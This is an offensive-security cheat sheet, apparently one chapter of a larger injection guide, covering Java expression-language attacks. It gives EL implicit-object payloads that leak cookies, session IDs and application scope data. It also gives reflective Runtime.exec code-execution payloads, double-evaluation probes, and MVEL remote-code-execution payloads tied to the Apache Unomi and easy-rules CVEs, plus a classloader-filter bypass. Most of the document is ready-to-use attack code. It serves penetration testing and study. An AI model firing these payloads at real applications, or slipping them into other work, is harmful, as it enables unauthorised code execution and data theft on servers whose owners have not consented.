# JSP / Jakarta EL and MVEL injection

Two engines that round out the Java EL family. **JSP/Jakarta EL** (`${}`/`#{}`) is mostly
an *info-leak* primitive — method calls were historically restricted — but EL 3.0 and
double-evaluation open RCE paths. **MVEL** is rare, but when present it is usually
*unsandboxed* and trivially RCE. Legend: `‹…›` placeholder · `▸` technique · `⚑` gotcha ·
`★` high-signal.

---

## Part 1 — JSP / Jakarta Unified EL

### Where it evaluates
- **`${ … }`** — *immediate* EL, evaluated as the JSP renders. Classic sink: a request
  value echoed **inside** an EL expression on the page, or a value that contains `${}` that
  the container re-parses.
- **`#{ … }`** — *deferred* EL, resolved later by a tag/JSF lifecycle. Mismatches between
  immediate and deferred evaluation cause double-evaluation bugs.
- **Hosts:** raw JSP pages, JSTL (`<c:out>`, `<c:set>`, `<c:if test>`, `<sql:query>`),
  Spring form taglib, JSF/Jakarta Faces components, SpringEL-backed tags.

### EL implicit objects — the info-leak surface ★
EL exposes implicit objects with **no method call required** — pure disclosure, low-noise,
often overlooked:
```
${pageContext}                      ${pageContext.request.remoteAddr}
${pageContext.request.getServerName()}       ${pageContext.session.id}
${header}        ${header['host']}        ${headerValues}
${param}         ${param.id}              ${paramValues}
${cookie}        ${cookie.JSESSIONID.value}
${initParam}     ${applicationScope}      ${sessionScope}     ${requestScope}
${pageContext.servletContext.serverInfo}     (container + version → version-pin CVEs)
```

**▸ Scope-map secret dump.** App config/attributes parked in a scope.
```
${applicationScope['dbConfig']}      ${sessionScope['user']}      ${requestScope}
```

### Reaching code execution from EL
Method invocation was blocked until **EL 2.2** (methods) / **EL 3.0** (full). On a modern
container (Tomcat 8+/9+/10) EL 3.0 is common, so:

**▸ E-RCE1. Reflective Runtime via a scope object ★.** Works even without `ImportHandler`.
```
${request.getClass().forName('java.lang.Runtime').getMethod('getRuntime').invoke(null).exec('id')}
${''.getClass().forName('java.lang.Runtime').getRuntime().exec('id')}
```

**▸ E-RCE2. ScopedAttribute / pageContext classloader traversal.** Reach the webapp loader.
```
${pageContext.request.getSession().getServletContext().getClassLoader().loadClass('java.lang.Runtime')...}
```

**▸ E-RCE3. Tomcat `ELProcessor` / ImportHandler exposed types.** When `Runtime` is importable.
```
${Runtime.getRuntime().exec('id')}            (only if the ImportHandler maps it)
```

**▸ E-RCE4. Double-evaluation EL (CVE-2011-2730 lineage) ★.** A stored/reflected value that
*contains* `${}` is re-parsed by a second EL pass. Classic in the **Spring form taglib** and
in taglib attributes with `rtexprvalue=true`, and in container-level
`isELIgnored`/SpEL-form-binding mismatches. Submit a value and watch for a *later* eval:
```
submit: ${7*7}      stored/shown → page re-evaluates → 49 (then escalate to E-RCE1)
```

**▸ E-RCE5. JSF/Jakarta Faces method expression.** `#{bean.method(param)}` where the param
or method name reaches the deferred EL — chain to a bean method that execs.
```
#{facesContext.externalContext.redirect(param.u)}      #{bean.run(param.cmd)}
```

⚑ If `${7*7}` returns `49` but reflective `Runtime` throws, you're likely on a container
that restricts method invocation (EL < 2.2) or a security manager is active — fall back to
the implicit-object **info leak** (still a reportable disclosure) and look for the
double-eval path.

---

## Part 2 — MVEL (MVFLEX Expression Language)

### Where it appears
MVEL backs several **rule / personalization / workflow engines**. When any of these
evaluates a user string, treat it as RCE:
- **Apache Unomi** — `script::` prefix in segment/condition values (CVE-2020-13942).
- **easy-rules-mvel** — `MVELRule` condition/action strings (CVE-2023-50571).
- **Drools / jBPM / OptaPlanner** — rule conditions and consequences.
- **OpenHAB** rules, **JBoss Overlord RTGov**, and any `MVEL.eval(...)` /
  `MVEL.executeExpression(...)` call on untrusted input.

### Sandbox reality
MVEL ships an optional `SecureFilteringClassLoader`, but most embeddings **don't enable
it**, and even when enabled it only blocks `loadClass()` — expressions that reference
**already-instantiated** classes (`Runtime`, `System`) skip the check
([Checkmarx/Unomi](https://www.checkmarx.com/blog/apache-unomi-cve-2020-13942-rce-vulnerabilities-discovered)).

### Detection
```
1+1        7*7        new String('x')          (org.mvel2.CompileException on bad input = MVEL)
```

### RCE payloads
**▸ M1. Direct Runtime (unsandboxed) ★.** MVEL executes Java statements directly.
```
Runtime r = Runtime.getRuntime(); r.exec("id");
new java.lang.ProcessBuilder({'bash','-c','id'}).start()
```

**▸ M2. Apache Unomi `script::` MVEL (CVE-2020-13942) ★.** Value after `script::` is MVEL.
```
"script::Runtime r = Runtime.getRuntime(); r.exec('touch /tmp/POC');"
```
Delivered in a condition's `propertyValue`/`parameterValues` in a `/context.json` POST.
⚑ Unomi was *also* OGNL-injectable in the same release — the OGNL variant uses the
reflection chain to reach `Runtime` without `loadClass`.

**▸ M3. easy-rules-mvel `MVELRule` (CVE-2023-50571).** Condition or action string is MVEL.
```
condition = "T(java.lang.Runtime).getRuntime().exec('id')"
action    = "Runtime.getRuntime().exec('id');"
```

**▸ M4. MVEL `T(...)` / reflection.** MVEL supports a subset of SpEL-like syntax.
```
T(java.lang.Runtime).getRuntime().exec('id')
org.mvel2.MVEL.eval("Runtime")
```

**▸ M5. MVEL class-reference bypass (filtered loader).** Use pre-instantiated classes.
```
System.getProperty('user.dir')          // skips SecureFilteringClassLoader.loadClass
```

### Impact / output
MVEL runs in the host JVM, so file read/write, SSRF, and process exec are all available
exactly as in SpEL (`04`). Read output by returning the command result from the expression
(`new String(r.exec('id').getInputStream()...)`) or via an OOB callout
(`07-exploitation-and-impact.md`).

> JSP-EL and MVEL both sit *inside* a bigger app — map every rule engine, taglib, and JSP
> that touches user input. Payload library: `08`. Blind/OOB: `07`.
